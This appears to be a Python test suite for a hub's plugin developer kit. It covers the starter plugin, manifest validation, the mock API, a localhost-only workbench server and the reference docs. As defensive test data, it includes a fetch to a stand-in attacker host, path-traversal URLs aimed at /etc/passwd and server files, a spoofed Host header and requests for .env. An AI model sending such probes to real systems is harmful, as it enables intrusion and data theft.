"""Hub 1.310.0: what a developer of plugins gets (docs/plugin-starter, docs/plugin-dev/plugin_dev.py, docs/plugin-api.md, docs/plugin-threat-model.md): the starter works on a hub, the tool
makes, checks, serves and packs a plugin by the hub's own limits, its stand-in answers as the hub does, and the reference names every call, permission, code and number of the code."""
from hub_tests.fixtures import *  # noqa: F401,F403  (sets the temporary data folder first)
import ast, base64, copy, importlib.util, json, re, shutil, subprocess, sys, threading, unittest, urllib.error, urllib.request, zipfile
import store
from hubstore import ask_files, board, plugin_app as pa, plugin_calls as pc, plugin_store as px, plugins as pl
from hubweb import plugin_web as pw
from hub_tests import plugin_app_cases as ac
from hub_tests.teamwork_users_cases import single
__all__=['PluginStarterTests','PluginDevTests','PluginReferenceTests']
STARTER=ROOT/'docs'/'plugin-starter'; TOOL=ROOT/'docs'/'plugin-dev'/'plugin_dev.py'
_spec=importlib.util.spec_from_file_location('plugin_dev',TOOL); dev=importlib.util.module_from_spec(_spec); _spec.loader.exec_module(dev)
_read=lambda p: (ROOT/p).read_text(encoding='utf-8')
def _temp(t): d=Path(tempfile.mkdtemp()); t.addCleanup(shutil.rmtree,d,True); return d

class PluginStarterTests(unittest.TestCase):
 def setUp(self): single(); ac.clear(); self.addCleanup(ac.clear); self.addCleanup(single)
 def test_it_installs_turns_on_and_works(self):
  z=dev.pack(STARTER,_temp(self)/'s.zip'); id='project-checklist'; p=store.create_project('Checklist '+tag())['id']
  store.plugin_install(zip_b64=base64.b64encode(z.read_bytes()).decode()); store.plugin_settings_set(id,app_projects=[p]); store.plugin_turn_on(id,approve=ac.row(id)['needs'])
  self.assertEqual(ac.row(id)['needs'],['screens','files_read[*.md]','files_write[checklist/]','data','agent_read','agent_data','agent_change','ask_board'])
  url=ac.po.plugin_open(id,'list',p)['url']; self.assertIn(b'checklist.js',pa.pa_file(pa.pa_opened(url.split('/')[2]),'index.html')); call=lambda m,**a: ac.call(m,a,p,id)['ok']
  call('data.put',collection='items',id='a',value=dict(done=False),title='Write it',rev=0); pc.plugin_item_save(p,id,'items','b',dict(done=False),'Read it',_who='Codex'); self.assertEqual([i['agent'] for i in call('data.list',collection='items')['items']],[False,True])
  self.assertEqual([x['id'] for x in pc.plugin_data_search(p,'write')['items']],['a']); self.assertEqual(call('files.save',files=[dict(path='checklist/checklist.md',text='# x\n')])['saved'],1); self.assertEqual(len(call('files.list',types=['md'])['files']),1)
  self.assertLess(sum(len(f.read_text(encoding='utf-8').splitlines()) for f in STARTER.iterdir()),200,'a template stays short')
 def test_a_request_reaches_the_board_whole_or_not_at_all(self):
  ac.on(); p=store.create_project('Whole '+tag())['id']; most=ac.call('hello',project=p)['ok']['limits']['detail']; got=ac.call('board.ask',dict(title='Long',detail='x'*(most-3)+'END',agent='reader'),p)['ok']
  self.assertTrue(ac._sql('SELECT detail FROM board_tasks WHERE id=?',got['id'])[0]['detail'].endswith('END')); self.assertEqual(ac.call('board.ask',dict(title='Long',detail='x'*(most+1)),p)['refused']['code'],'too_large')
 @unittest.skipUnless(shutil.which('node'),'needs node')
 def test_as_a_person_uses_it(self):
  js=_temp(self)/'dev.js'; js.write_text(dev.JS,encoding='utf-8'); r=subprocess.run(['node',str(ROOT/'portal_tests'/'plugin_starter_test.js'),str(js)],capture_output=True,text=True,timeout=120)
  self.assertEqual(r.returncode,0,r.stdout+r.stderr[-4000:]); self.assertIn('the starter: ok',r.stdout); self.assertIn('the workbench: ok',r.stdout)

class PluginDevTests(unittest.TestCase):
 def folder(self,m=None,**files):
  d=_temp(self)/'mine'
  for n,t in {'plugin.json':json.dumps(m or ac.APP),'index.html':'<script src="_hub/aihub.js"></script><script src="app.js"></script>','app.js':'1',**files}.items(): f=d/n; f.parent.mkdir(parents=True,exist_ok=True); f.write_text(t,encoding='utf-8')
  return d
 def test_its_limits_are_the_hubs(self):
  for mod,names in ((pa,'PA_API PA_SCREENS PA_OPENS PA_PATTERNS PA_COLLECTIONS PA_SITES PA_PARTS PA_FILES_MAX PA_ZIP_MAX PA_UNPACKED_MAX PA_FILE_MAX PA_PART_HOSTS'),(pl,'PL_MANIFEST_MAX PL_NAME_MAX PL_TEXT_MAX PL_INSTR_MAX PL_MAX'),
   (px,'PX_VALUE_MAX PX_TEXT_MAX PX_TITLE_MAX PX_ITEMS_MAX PX_MB PX_BATCH PX_PAGE'),(pc,'PC_TEXT_MAX PC_PIECE PC_SAVE_FILES PC_SAVE_BYTES PC_ASK_TITLE PC_ASK_HEAD'),(board,'DETAIL_MAX')):
   for n in names.split(): self.assertEqual(getattr(dev,n),getattr(mod,n),n)
  self.assertEqual({k:dev.MIME.get(k,'application/octet-stream') for k in dev.PA_TYPES},pa.PA_TYPES); self.assertEqual(set(dev.PL_KEYS),set(pl.PL_KEYS))
  self.assertEqual(','.join(f"'{k}'" for k in dev.APP_KEYS),re.search(r"_pa_only\(a,'app',\(([^)]*)\)",_read('hubstore/plugin_app.py'))[1])
  self.assertEqual([x.pattern for x in (dev.PATTERN,dev.HOST,dev.NAME,dev.KEY,dev.PLUGIN_ID)],[x.pattern for x in (pa.PA_PATTERN_RE,pa.PA_HOST_RE,pa.PA_NAME_RE,pa.PA_KEY_RE,pl.PL_ID_RE)]); self.assertEqual(dev.csp('B/',['a.example']),pw.plugin_csp('B/',['a.example']))
  ast.parse(_read('docs/plugin-dev/plugin_dev.py'),feature_version=(3,9))
 def test_it_refuses_what_the_hub_refuses(self):
  part=dict(key='a',name='A',license='MIT',url='https://registry.npmjs.org/a.tgz',sha256='0'*64,files={'a.js':'package/a.js'}); s=ac.APP['app']['screens'][0]; top=lambda **k: dict(ac.APP,**k); parts=lambda **k: ac.app(parts=[dict(part,**k)])
  for good in (ac.APP,parts(),ac.app(sites=[]),top(app=None)): self.assertEqual(dev.manifest_problems(copy.deepcopy(good)),[]); pl._pl_manifest(copy.deepcopy(good))
  for bad in (top(x=1),top(id='A'),top(version='1'),top(hub='1.310.0'),top(computer={}),top(name=''),top(agents=[dict(key='a',name='A',instructions='x'*6001)]),top(agents=[],app=None),ac.app(api=2),ac.app(screens=[]),ac.app(screens=[dict(s,key='a_b')]),ac.app(screens=[s,s]),ac.app(screens=[dict(s,entry='../x.html')]),
   ac.app(screens=[dict(s,where='home')]),ac.app(files=dict(read=['../*'])),ac.app(files=dict(read=['a/../b'])),ac.app(data=[dict(name='A b')]),ac.app(data=[dict(name='a',agents='all')]),ac.app(board='yes'),ac.app(sites=[dict(host='localhost',why='x')]),ac.app(sites=[dict(host='10.0.0.1',why='x')]),ac.app(sites=[dict(host='a.com')]),
   ac.app(opens=[dict(types=['pdf'],screen='all',label='x')]),parts(url='http://registry.npmjs.org/a.tgz'),parts(url='https://github.com/a/b/raw/x.zip'),parts(sha256='x'),parts(files={'_hub/a.js':'a.js'}),parts(files={'a/':'a.js'}),parts(files={}),ac.app(screens='x',data='y',opens=[1])):
   with self.subTest(json.dumps(bad)[-120:]):
    with self.assertRaises(ValueError): pl._pl_manifest(copy.deepcopy(bad))
    self.assertTrue(dev.manifest_problems(copy.deepcopy(bad)))
 def test_check_finds_what_the_frame_blocks(self):
  page='<script src="_hub/aihub.js"></script><script>var a=1</script><img src="https://x.example/a.png"><img src="/a.png"><img src="gone.png"><button onclick="go()">x</button><iframe src="a.html"></iframe><form action="/x"></form><a href="https://ok.example">x</a>'
  code='// localStorage in a comment\nimport x from "react";import "./there.js";localStorage.x=1;alert(1);fetch("https://api.crossref.org/x");fetch(`https://evil.example/${1}`);new Worker("w.js")'
  got=dev.check(self.folder(**{'index.html':page,'app.js':code,'a.css':'a{background:url(https://x.example/b.png)}@import "gone.css";'})); self.assertEqual(got['hub'],[]); said='\n'.join(got['frame'])
  for w in ('written into the page','https://x.example/a.png','loads /a.png','gone.png','onclick','<iframe>','sends nothing','imports react','./there.js','evil.example','b.png','gone.css'): self.assertIn(w,said)
  self.assertNotIn('crossref',said); self.assertNotIn('ok.example',said); self.assertEqual(len(got['look']),3,got['look']); self.assertIn('hub.worker','\n'.join(got['look']))
  got=dev.check(self.folder(**{'run.exe':'x','a b.js':'x','_hub/x.js':'x','.env':'KEY=1','index.html':'x'}))['hub']; self.assertEqual(len(got),3,got); self.assertIn('is not JSON',dev.check(self.folder(**{'plugin.json':'{'}))['hub'][0])
  for d in (STARTER,pl.PL_BUNDLED_DIR/'research-library',pl.PL_BUNDLED_DIR/'point-and-fix'): self.assertEqual(dev.check(d),dict(hub=[],frame=[],look=[]),d)
 def test_new_and_zip(self):
  t=_temp(self); d=t/'My Shelf!'; name='Tom & "Co" <b>'; self.assertEqual(dev.make_new(d,name=name),'my-shelf'); self.assertEqual(json.loads((d/'plugin.json').read_text(encoding='utf-8'))['name'],name); self.assertIn('Tom &amp; &quot;Co&quot; &lt;b&gt;',(d/'index.html').read_text(encoding='utf-8')); self.assertEqual(dev.check(d)['hub'],[])
  with self.assertRaises(SystemExit): dev.make_new(d)
  (d/'.secret').write_text('x'); (d/'.parts').mkdir(); (d/'.parts'/'big.js').write_text('x'); z=dev.pack(d); one=z.read_bytes(); self.assertEqual(sorted(zipfile.ZipFile(z).namelist()),['checklist.js','index.html','plugin.json','style.css']); self.assertEqual(dev.pack(d).read_bytes(),one,'the same files, the same ZIP')
  self.assertTrue(store.plugin_check(zip_b64=base64.b64encode(one).decode())['app']['screens']); self.assertEqual(sorted(x.name for x in t.iterdir()),['My Shelf!','my-shelf.zip'],'beside the folder and nowhere else')
  with self.assertRaises(SystemExit): dev.pack(d,d/'out.zip')
  (d/'index.html').unlink()
  with self.assertRaisesRegex(SystemExit,'would refuse'): dev.pack(d)
 def test_the_stand_in_answers_as_the_hub_does(self):
  self.assertEqual(set(dev.Mock.METHODS),({*pc.METHODS}-{'previews.look','previews.open','previews.enter','previews.close'})|{'previews.show','previews.hide','previews.pick'}); files={'a.pdf':'%PDF','notes/n.md':'hello','README.md':'x'}; src=_temp(self); (src/'notes').mkdir(); (src/'.env').write_text('KEY')
  for k,v in files.items(): (src/k).write_bytes(v.encode())
  single(); ac.clear(); self.addCleanup(ac.clear); self.addCleanup(single); ac.on(); p=store.create_project('Twin '+tag())['id']; store.checkpoint(p,0,'files',files=ac.b64(files)); m=dev.Mock(self.folder(),src); paper=lambda **k: dict(collection='papers',id='a',**k); save=lambda *f: ('files.save',dict(files=list(f)))
  def shape(v):
   if isinstance(v,dict): return {k:shape(x) for k,x in v.items()}
   return [shape(x) for x in v[:1]] if isinstance(v,list) else 'number' if isinstance(v,(int,float)) and not isinstance(v,bool) else type(v).__name__
  plain=lambda v: re.sub(r'"(made|updated|now|by|made_by)": ("[^"]*"|[\d.]+)','',json.dumps(v,sort_keys=True))
  for method,a in (('hello',{}),('files.list',{}),('files.list',dict(types=['.PDF'])),('files.text',dict(path='notes/n.md')),('files.text',dict(path='README.md')),('files.text',dict(path='notes/none.md')),('files.read',dict(path='a.pdf',offset=1,length=2)),
   save(dict(path='notes/n.md',text='two'),dict(path='notes/b.md',data='eA==')),save(dict(path='notes/n.md',text='two')),save(dict(path='README.md',text='y')),save(),save(dict(path='notes/b.md',remove=True)),save(dict(path='notes/x.md')),save(dict(path='notes/x.md',data='***')),
   ('data.put',paper(value=dict(x=1),title='On  Beans',text='Beans are good',rev=0)),('data.put',paper(value=1,rev=0)),('data.put',paper(value=2,rev=1)),('data.put',paper(value='x'*(px.PX_VALUE_MAX+1))),('data.put',paper(value=1,extra=1)),('data.put',dict(collection='nope',id='a',value=1)),
   ('data.get',dict(collection='papers',id='a')),('data.get',dict(collection='papers',id='z')),('data.put_many',dict(collection='notes',items=[dict(id=f'n{i}',value=i,text='bean '*i) for i in range(4)])),('data.list',dict(collection='notes',limit=2)),('data.list',dict(collection='notes',prefix='n3')),
   ('data.search',dict(q='BEAN')),('data.search',dict(q=' ')),('data.usage',{}),('data.remove',dict(collection='notes',ids=['n0','zz'])),('board.ask',dict(title='T',detail='D',agent='reader')),('board.ask',dict(title='')),('board.ask',dict(title='T',agent='no')),('board.ask',dict(title='T',detail='x'*8000)),
   ('board.list',{}),('board.get',dict(id='no')),('nope',{}),('previews.list',{})):
   with self.subTest(method+' '+json.dumps(a)[:80]):
    theirs,mine=ac.call(method,a,p),m.call(method,a); code=lambda r: (r.get('refused') or {}).get('code'); self.assertEqual(code(theirs),code(mine),(theirs,mine))
    if method=='hello': self.assertEqual(theirs['ok']['limits'],mine['ok']['limits']); self.assertEqual(set(theirs['ok']['may']),set(mine['ok']['may']))
    else: self.assertEqual(shape(theirs.get('ok')),shape(mine.get('ok')))
    if method in ('data.usage','data.list','data.search','data.get'): self.assertEqual(plain(theirs.get('ok')),plain(mine.get('ok')))
  self.assertEqual([(src/'notes'/'n.md').read_bytes(),(src/'notes'/'b.md').exists()],[b'hello',False],'the folder of the project is only read')
  m.now=lambda: time.time()+60; id=m.call('board.list')['ok'][0]['id']; t=m.call('board.get',dict(id=id))['ok']; self.assertEqual(t['status'],'done'); self.assertTrue(base64.b64decode(m.call('board.picture',dict(id=id,name=t['pictures'][0]['name']))['ok']['data']).startswith(b'\x89PNG'))
  no=lambda *a,**k: m.call(*a,**k)['refused']['code']; self.assertEqual([no('data.put',paper(value=1),viewer=True),no('data.usage',refuse='full'),no('files.list',project=False)],['refused','full','project']); self.assertFalse(m.call('hello',viewer=True)['ok']['may']['data'])
 def test_the_workbench_serves_this_computer_alone(self):
  s=dev.server(self.folder(**{'.parts/v/lib.js':'2','.env':'KEY'})); self.addCleanup(s.server_close); self.addCleanup(s.shutdown); threading.Thread(target=s.serve_forever,daemon=True).start(); self.assertEqual(s.server_address[0],'127.0.0.1'); at=f'http://127.0.0.1:{s.server_port}'
  direct=urllib.request.build_opener(urllib.request.ProxyHandler({})).open
  def get(path,data=None,**h):
   try: r=direct(urllib.request.Request(at+path,data,{k.replace('_','-'):v for k,v in h.items()}),timeout=20)
   except urllib.error.HTTPError as e: r=e
   with r: return r.status,r.headers,r.read()
  for f in ('/','/dev.js','/dev.css','/static/style.css','/static/js/plugin-host.js','/static/js/ask.js'): self.assertEqual(get(f)[0],200,f)
  base=dev.AT; self.assertRegex(base[1:]+'index.html',r'^oauth/plugin/[\w-]{16,}/[\w./-]+$','the form static/js/plugin-host.js takes'); self.assertEqual(get(base+'index.html',Sec_Fetch_Dest='iframe')[1]['Content-Security-Policy'],pw.plugin_csp(at+base,['api.crossref.org']))
  self.assertEqual(get(base+'_hub/aihub.js',Origin='null')[1]['Access-Control-Allow-Origin'],'null'); self.assertEqual(get(base+'v/lib.js')[2],b'2'); self.assertEqual(get(base+'index.html',Sec_Fetch_Dest='document')[0],404); self.assertEqual(get('/',Host='evil.example')[0],403)
  for f in (base+'plugin.json',base+'.env',base+'../../../etc/passwd',base+'%2e%2e/plugin.json','/static/../server.py','/static/js/%2e%2e/%2e%2e/server.py','/dev/call'): self.assertEqual(get(f)[0],404,f)
  body=json.dumps(dict(op='plugin_call',args=dict(method='hello',project_id='sample'))).encode(); self.assertIn('ok',json.loads(get('/dev/call',body,Origin=at,X_Plugin_Dev='1')[2])); self.assertEqual([get('/dev/call',body,Origin='null',X_Plugin_Dev='1')[0],get('/dev/call',body,Origin=at)[0]],[403,403])
 def test_as_a_command(self):
  run=lambda *a: subprocess.run([sys.executable,str(TOOL),*map(str,a)],capture_output=True,text=True,timeout=60); d=_temp(self)/'one'; self.assertEqual(run('new',d).returncode,0); r=run('check',d); self.assertEqual((r.returncode,r.stdout),(0,'Nothing in the way: the hub takes this plugin.\n'))
  (d/'x.exe').write_text('x'); r=run('check',d); self.assertEqual(r.returncode,1); self.assertIn('The hub refuses this',r.stdout); self.assertNotEqual(run('zip',d).returncode,0); (d/'x.exe').unlink(); r=run('serve',d,'--hub-files',d); self.assertNotEqual(r.returncode,0); self.assertIn('copy of the hub',r.stderr)

class PluginReferenceTests(unittest.TestCase):
 def test_every_call_permission_and_code_is_in_it(self):
  doc=_read('docs/plugin-api.md'); sdk=_read('static/plugin-sdk.js'); host=_read('static/js/plugin-host.js'); calls=_read('hubstore/plugin_calls.py')+_read('hubstore/plugin_store.py')
  for m in pc.METHODS:
   if m not in ('previews.look','previews.open','previews.enter','previews.close'): self.assertIn(f'`{m}`',doc)   # those four are the hub's own page's (hubstore/plugin_previews.py)
  parts=[x.split(':{',1) for x in re.split(r'\n  (?=\w)',sdk[sdk.index('const aihub='):sdk.index('for(const k of')]) if re.match(r'(files|data|board|previews|ui|params):\{',x)]; self.assertEqual(len(parts),6); names=[f'hub.{p}.{n}(' for p,body in parts for n in re.findall(r'(?:^|[\s,{])(\w+):(?=async|\w+=>|\()',body)]; self.assertGreater(len(names),30)
  for n in names+['hub.on(','hub.asset(','hub.worker(','aihub.ready()']: self.assertIn(n,doc)
  codes=(set(re.findall(r"PluginRefused\('(\w+)'",calls))|set(re.findall(r"pluginHostFault\('(\w+)'",host))|set(re.findall(r"fail\('(\w+)'",sdk))|{'changed','refused','offline'})-{'parts'}   # parts: only the hub's own page hears it (plugin_open)
  for c in codes: self.assertRegex(doc,rf'(?m)^\| `{c}` \|',c)
  self.assertEqual({*re.findall(r'<option>(\w+)',dev.PAGE.split('>nothing')[1].split('</select>')[0]),'closed'},codes,'the workbench can refuse with each')
  for k,words in pa.PA_WORDS.items(): self.assertIn(f'`{k}`',doc); self.assertIn(words,doc)
  for k in ('files_read[*.pdf,notes/]','files_write[library/]'): self.assertIn(f'`{k}`',doc); self.assertIn(pa.pa_perm_text(k),doc)
  for k in ('`site[','`parts[','plugin_data_search','plugin_data_get','plugin_data_save',*(f'`{k}`' for k in set(dev.APP_KEYS)-{'code'}|set(dev.PL_KEYS)),*('--'+v for v in re.findall(r'[\w-]+',re.search(r'PLUGIN_HOST_LOOK=\((.*?)\)\.split',host,re.S)[1])),
   *(f'`{c}`' for c in 'primary ghost danger sm panel row grow toolbar pill muted list empty skel sr-only'.split())): self.assertIn(k,doc)
 def test_the_numbers_are_the_codes(self):
  held=re.search(r'PLUGIN_HOST_LIMITS=\{(.*?)\}',_read('static/js/plugin-host.js'))[1].replace('PLUGIN_HOST_MIB','1048576'); at=lambda k: eval(re.search(rf'\b{k}:([\d*]+)',held)[1]); mib=lambda n: f'{n/1048576:g} MiB'; n=lambda x: f'{x:,}'
  self.assertEqual((ask_files.FILE_MAX,ask_files.FILES_TOTAL,ask_files.FILES_MAX),(at('ask_file'),at('ask_all'),at('ask_files')))
  want={'plugin.json':f'{pl.PL_MANIFEST_MAX//1024} KiB','The ZIP':mib(pa.PA_ZIP_MAX),'All files unpacked':mib(pa.PA_UNPACKED_MAX),'One file of the plugin':mib(pa.PA_FILE_MAX),'Files in the ZIP':n(pa.PA_FILES_MAX),'Screens':n(pa.PA_SCREENS),'Entries of `opens`':n(pa.PA_OPENS),'Patterns in `read` and in `write`, each':n(pa.PA_PATTERNS),
   'Collections':n(pa.PA_COLLECTIONS),'Sites':n(pa.PA_SITES),'Parts':n(pa.PA_PARTS),'A part, as downloaded':mib(pa.PA_PART_MAX),'What a part gives, unpacked':mib(pa.PA_PART_UNPACKED),'Files a part gives':n(pa.PA_PART_FILES),'Widgets, agents and jobs, each':n(pl.PL_MAX),'The instructions of an agent':n(pl.PL_INSTR_MAX)+' characters',
   'Calls at once':n(at('calls')),'Calls that wait':n(at('waiting')),'What waiting calls hold together':mib(at('held')),'Messages in 10 seconds before the screen is closed':n(at('flood')),'Starts of the page in a minute before it is closed':n(at('starts')),'Calls of one person to one plugin in a minute':n(pc.PC_RATE[0]),
   'A file read with `files.bytes`':mib(at('file')),'A file read with `files.text`':mib(pc.PC_TEXT_MAX),'Files in one `files.save`':n(pc.PC_SAVE_FILES),'All of one `files.save`':mib(pc.PC_SAVE_BYTES),'The value of an item, and its text, each':f'{px.PX_VALUE_MAX//1024} KiB','The title of an item':n(px.PX_TITLE_MAX)+' characters','The id of an item':'200 characters',
   'Items in one `putMany`':n(px.PX_BATCH),'Ids in one `remove`':'1,000','Items in one page of `data.list`':f'{px.PX_PAGE} (100 when you do not say)','Results of `data.search`':'100 (30 when you do not say)','Words of one search':'16','What a plugin keeps in one project':'%d MiB, or what an owner sets, %d to %d'%(px.PX_MB,*px.PX_MB_LIMITS),
   'Items a plugin keeps in one project':n(px.PX_ITEMS_MAX),'The title of a request':n(pc.PC_ASK_TITLE)+' characters','The detail of a request':f'{n(board.DETAIL_MAX-pc.PC_ASK_HEAD)} characters, less the longest agent of the plugin','Files with a request':n(at('ask_files')),'A file with a request, and all of them':f"{mib(at('ask_file'))}, {mib(at('ask_all'))}",
   'Parameters':f"20 names, {n(at('params'))} characters together",'A notice':'300 characters, 5 in 10 seconds','A text to copy':'1,048,576 characters','A web address to open':'2,000 characters'}
  table=dict(re.findall(r'(?m)^\| ([^|]+?) \| ([^|]+?) \|$',_read('docs/plugin-api.md').split('## All limits')[1])); table.pop('What',0); table.pop('---',0); self.assertEqual(table,want)
 def test_the_guides_are_in_help_and_name_real_places(self):
  from hubweb.help_docs import help_docs_list
  guides=('docs/plugin-api.md','docs/plugin-threat-model.md','docs/plugins.md'); self.assertLessEqual(set(guides),{g['path'] for g in help_docs_list()['guides']}); self.assertIn('## Previews',_read(guides[0]))
  for f in guides:
   for name in re.findall(r'`((?:hubstore|hubweb|static|hub_tests|portal_tests|docs|builtin)/[\w./-]+\.\w+)`',_read(f)): self.assertTrue((ROOT/name).is_file(),f+' names '+name)
